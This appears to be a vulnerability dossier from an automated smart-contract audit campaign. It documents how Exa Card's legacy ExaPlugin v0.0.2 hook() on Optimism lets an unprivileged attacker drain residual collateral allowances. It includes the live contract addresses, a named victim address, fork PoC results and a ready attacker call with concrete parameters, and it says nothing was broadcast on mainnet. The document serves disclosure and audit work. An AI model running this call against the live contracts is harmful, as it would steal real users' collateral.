# Exa Card — legacy ExaPlugin v0.0.2 `hook()` trusts caller-supplied `sender` and drains residual collateral allowances

**Target:** `exa-card` (queue rank 2188, wave 44, agent 20; Crypto Card Issuer / `payments-fintech`)
**Chains in scope:** Optimism (10), Base (8453)
**Severity:** High (unprivileged external extraction; no admin/keeper role required)
**Dossier ID:** exa-card-legacy-hook-allowance-drain (parent assigns campaign EX ID)

---

## 1. Summary

Exa Card's legacy Optimism `ExaPlugin` v0.0.2 at `0x96889Bcf91f24efb6D68Ce27638dE4f374c7E73F` exposes a Velodrome-style `hook(address sender, uint256 amount0Out, uint256 amount1Out, bytes data)` entry point. The function uses its **caller-supplied `sender` argument** instead of `msg.sender` in the check intended to restrict callers to the plugin/account path:

```solidity
function hook(address sender, uint256 amount0Out, uint256 amount1Out, bytes calldata data) external {
    require(sender == address(this), "..."); // trusts user-supplied arg, not msg.sender
    VelodromeCallbackData memory v = abi.decode(data, (VelodromeCallbackData));
    // ...
    uint256 actualRepay = EXA_USDC.repayAtMaturity(v.maturity, v.positionAssets, maxRepay, v.borrower);
    assert(actualRepay == maxRepay);
    v.collateralMarket.withdraw(v.collateralAssets, msg.sender, v.borrower);
}
```

The verified source also shows the pre-EXA-11 `repay`/`crossRepay` path left users' **collateral-market allowances to the plugin** in place after repayment. Any external actor can pass `sender = plugin`, select any borrower with a live debt position and a residual allowance to the plugin, set `positionAssets`/`amount0Out` so the repayment returns the tiny requested amount, and cause the plugin to call `collateralMarket.withdraw(collateralAssets, msg.sender, borrower)`. The collateral shares are redeemed and transferred to the attacker while the victim's allowance is consumed.

A live CI fork PoC at Optimism block **161431921** proved the theft with no privileged role:
- victim `0x7882Bf99EDbd11f2E10bcE90A98Aef322BC0aaA3`
- plugin `0x96889Bcf91f24efb6D68Ce27638dE4f374c7E73F`
- collateral market `MKT_WETH` `0xc4d4500326981eacD020e20A81b1c479c161c7EF`
- residual allowance before: `1,533,561,452,565,486` shares
- WETH assets withdrawn: `1,626,603,224,355,771` wei (`0.001626603224355771 WETH`)
- attacker WETH gain: `1,626,603,224,355,771` wei
- allowance after: `0`

The current Optimism/Base ExaPlugin contracts (`0x3d73...` / `0x0aa3...`) were mapped separately and are **not** the legacy v0.0.2 code path. The legacy Optimism family (four factories/plugins, owner `0xe61Bdef3FFF4C3CF7A07996DCB8802b5C85B665a`, created Jul–Oct 2024) remains live with residual approvals from prior users; a partial Optimism `Approval` log scan to block ~133.6M found 1,214 events, 371 owner-spender-market pairs, 88 nonzero residual allowances across 74 owners while RPC rate-limited the scan.

---

## 2. Affected deployments

### Primarily affected (Optimism, chainId 10)

| Role | Address | Evidence |
|---|---|---|
| Legacy ExaPlugin v0.0.2 | `0x96889Bcf91f24efb6D68Ce27638dE4f374c7E73F` | verified Etherscan V2 source; `EXA_PLUGIN()` of legacy factory `0xcbeaAF42Cc39c17e84cBeFe85160995B515A9668` |
| Legacy factory | `0xcbeaAF42Cc39c17e84cBeFe85160995B515A9668` | verified source; creates/points to v0.0.2 plugin |
| Other legacy factories/plugins | factories `0x8D493AF799162Ac3f273e8918B2842447f702163`, `0x6E1b5A67adD32E8dC034c23b8022b54821ED297b`, `0x3427a595eD6E05Cc2D8115e28BAd151cB879616e` → plugins `0xBeE265C71eDDAEFA035b6966d8F744261E5dd182`, `0xED75D46c52184c1b42dD1BD6C6E1afEA2B91991D`, `0x9aac010e4EE770168182A4a65E07aab36b1cA526` | `contracts/deploy.json`, `EXA_PLUGIN()`, verified Etherscan V2 sources |
| Legacy factory owner/deployer | `0xe61Bdef3FFF4C3CF7A07996DCB8802b5C85B665a` | factory ownership/creation evidence Jul–Oct 2024 |

### Current Exa Card family (mapped; not the exploited v0.0.2 code)

Optimism: EXA token proxy `0x1e925de1c68ef83bd98ee3e130ef14a50309c01b` (impl `0x3c3a02b4e7576ed584e71a29d311084d44ed3442`), current ExaPlugin v1.0.0 `0x3d73d0fb9e63c49ba8e9cd738964d5e08c047f3e`, IssuerChecker `0x59a644e490e48235adf8ba9b814a4f666c4feb3a`, ProposalManager `0x6817974ca2c354f2fa40d8349b725b5bf81c8338`, Refunder `0xd5f8c9d87b7691449dec453d041d9054e0fdd228`, ExaPreviewer `0x53f528cbdfc9568a8eeee4408588bb628dcbf6a9`, WebauthnOwnerPlugin `0x8f498c8240e621f8050249d1c2f5f2aaee484ca0`, ExaAccountFactory v1.0.0 `0x961eba47650e2198a959ef5f337e542df5e4f61b`, v1.1.0 `0xad92a288ce0cc869129cda518af2baaf69ffa026`, ExaAccount impl `0x0046000000000151008789797b54fdb500E2a61e`.

Base: EXA token proxy same address (impl `0xb500685bbee068f58da7048a84038111b061b3b6`), ExaPlugin v1.1.0 `0x0aa3529ae5fdbceb69cf8ab2b9e2d3af85860469` with EXTENSION `0xb538C155862dca490688E6B1AF8fA850A52613Bd`, IssuerChecker `0x9adcf1d79423f478aea60fb233f1fdf56d0ff6bd`, ProposalManager `0xb92e0a6e56d60aed6b99c21350d9de56ca8c648f`, Refunder `0xaec84eac74981ab22905919cb282b78c7ca782df`, shared ExaPreviewer `0x53f5...`, WebauthnOwnerPlugin `0xbd9c70db872fdd9029ee5fa2a0ea30eabf7a1583`, factories v1.0.0/v1.1.0 and ExaAccount impl at same addresses. Full list: `addresses/exa-card.json`.

---

## 3. Bug path

1. Attacker identifies a victim with a live fixed/borrow position at a maturity (`borrower`) and a nonzero residual ERC-20 allowance from `borrower` to legacy plugin `0x9688...` on a collateral market (e.g. `MKT_WETH`).
2. Attacker calls `ExaPlugin.hook(plugin, 1, 0, abi.encode(VelodromeCallbackData({maturity: 1799884800, borrower: victim, positionAssets: 1, collateralMarket: MKT_WETH, collateralAssets: shares, fee: 0})))` directly.
3. `hook` checks `sender == address(this)` using the attacker-supplied `sender = plugin`, so the check passes.
4. `EXA_USDC.repayAtMaturity(maturity, 1, maxRepay, victim)` returns `1` (attacker seeds the plugin with 1 micro-USDC from an existing USDC holder on the fork; no victim funds are used). `assert(actualRepay == maxRepay)` passes.
5. `collateralMarket.withdraw(shares, msg.sender, victim)` spends the victim's residual allowance to the plugin, redeems the collateral shares, and transfers the underlying WETH to `msg.sender` (attacker).
6. Attacker keeps the WETH; victim's allowance drops by `shares` (to zero for the PoC victim) and the victim loses the collateral shares. No admin/owner/keeper signature is checked anywhere in the path.

The same unprivileged `hook()` exists on the other legacy Optimism plugin deployments in the same family; applicability depends on the exact deployed version and residual allowance state. The v0.0.2 victim has a live allowance and fixed position at the CI fork block; the same path can be repeated against other owners/maturities/markets whose residual allowances remain nonzero.

---

## 4. Before/after state and economics

| Item | Before exploit (Optimism block 161431921) | After exploit |
|---|---|---|
| Victim `0x7882...` → plugin `MKT_WETH` allowance | `1,533,561,452,565,486` shares | `0` |
| Attacker WETH balance | `0` | `+1,626,603,224,355,771` wei |
| Victim MKT_WETH collateral shares | `1,533,561,452,565,486` (collateralizable) | `0` (withdrawn) |
| Attacker initial capital | 1 micro-USDC (seed on fork) | dust consumed |
| Native USDC balance of attacker/plugin | 0 / 0 after repay | 0 / 0 |
| Net attacker value | 0 | `0.001626603224355771 WETH` ≈ `$2.49` at `$1533.16/WETH` (checked price `1533160564650000000000` 18-dec USD in fork state) |

Gas on Optimism is tiny relative to the residual WETH; the bug is economically positive for any victim collateral above ~gas. The selected PoC victim is one of 88 nonzero legacy-allowance rows found in the partial scan; total impact can be larger where additional residual allowances remain above dust. This is a live deployed-code path, not a model-only finding: `poc2.log` records the exact contract calls, `Withdraw` event, `Transfer` of WETH to the test contract, and `ExploitResult` emitted with block `161431921`, `allowanceBefore=1533561452565486`, `assetsWithdrawn=1626603224355771`, `wethGain=1626603224355771`, `allowanceAfter=0`.

---

## 5. PoC and reproduction

- Test source: `research/campaigns/remaining-defi-categories/waves/wave_44/work/exa-card/poc/test/ExaCardLegacyHook.t.sol`
- Foundry config: `research/campaigns/remaining-defi-categories/waves/wave_44/work/exa-card/poc/foundry.toml`
- CI workflow/run: GitHub Actions run `52299585272` (job `poc2`), success; artifact log:
  `research/campaigns/remaining-defi-categories/waves/wave_44/work/exa-card/ci-artifacts/run-52299585272/audit-ci-w44-exa-card-poc2/ci-output/poc2.log`
- Local copy of the success log: `research/campaigns/remaining-defi-categories/waves/wave_44/work/exa-card/evidence/poc2.log`
- Fork/block: Optimism public RPC fork at block `161431921` (CI forked latest at execution time; the trace log records `blockNumber: 161431921`; pinned `cast block 161431921` timestamp available in the run environment).
- CI command shape: `forge test --match-test testExploit_legacyHookStealsWeth -vvv | tee poc2.log` with `set -o pipefail` (CI RPC `OPTIMISM_RPC=https://optimism-rpc.publicnode.com`; earlier run 52299451905 failed on invalid checksum literals and its artifacts were discarded).
- Assertions: `allowanceBefore > 0`, `assets > 0`, `previewWithdraw(assets) <= allowanceBefore`, then after `hook(...)`: `wethGain == assets && wethGain > 0`, `allowanceAfter < allowanceBefore`, and attacker/plugin USDC dust balances zero.

Minimal attacker call:
```solidity
IExaPluginLegacy(0x96889Bcf91f24efb6D68Ce27638dE4f374c7E73F).hook(
    0x96889Bcf91f24efb6D68Ce27638dE4f374c7E73F,
    1,
    0,
    abi.encode(VelodromeCallbackData({
        maturity: 1799884800,
        borrower: 0x7882Bf99EDbd11f2E10bcE90A98Aef322BC0aaA3,
        positionAssets: 1,
        collateralMarket: 0xc4d4500326981eacD020e20A81b1c479c161c7EF,
        collateralAssets: 1_626_603_224_355_771, // assets from previewRedeem(allowanceBefore)
        fee: 0
    }))
);
```

---

## 6. Risks, limits and notes

- **Victim-specific preconditions:** a live fixed debt position at the selected maturity and a nonzero residual collateral-market allowance to the legacy plugin are required. The PoC uses one live Optimism victim; other legacy plugin instances/versions and owners must be checked for the same state.
- **Allowance amount vs. assets:** `collateralAssets` must equal assets redeemable via `previewRedeem(allowanceBefore)`; `previewWithdraw(assets) <= allowanceBefore` was checked in the test. No share-price/oracle manipulation was needed.
- **Current plugins:** current ExaPlugin v1.0.0 on OP and v1.1.0 on Base are separate deployments from the legacy v0.0.2 code; this dossier does not claim the current v1.x code has the same bug.
- **Other legacy factories:** the four legacy Optimism factories/plugins were mapped by lineage; the exploit is proven on v0.0.2 `0x9688...`. Do not assume the other legacy implementations are vulnerable without verifying their exact deployed bytecode/allowance residuals.
- **Scan limit:** legacy `Approval` log scan reached block ~133.6M before RPC 429; 1,214 events, 371 owner-spender-market pairs, 88 nonzero allowances across 74 owners. This likely undercounts latest approvals/allowances; the live victim and CI trace are the proof.
- **No mainnet transaction was broadcast.** All work is read-only/fork-simulation; the attacker seed in the PoC is funded from an existing holder on the fork and does not alter live state.
- **Falsifier:** any on-chain observation at the pinned block showing `sender == address(this)` also requires `msg.sender == address(this)`, or `repayAtMaturity`/`withdraw` reverting for the crafted callback, or victim allowance `MKT_WETH.allowance(victim, plugin) == 0` / no live fixed position at the maturity, would overturn the PoC for that victim. Any later transaction showing the legacy plugin was drained/disabled or allowances revoked would change the live impact estimate.
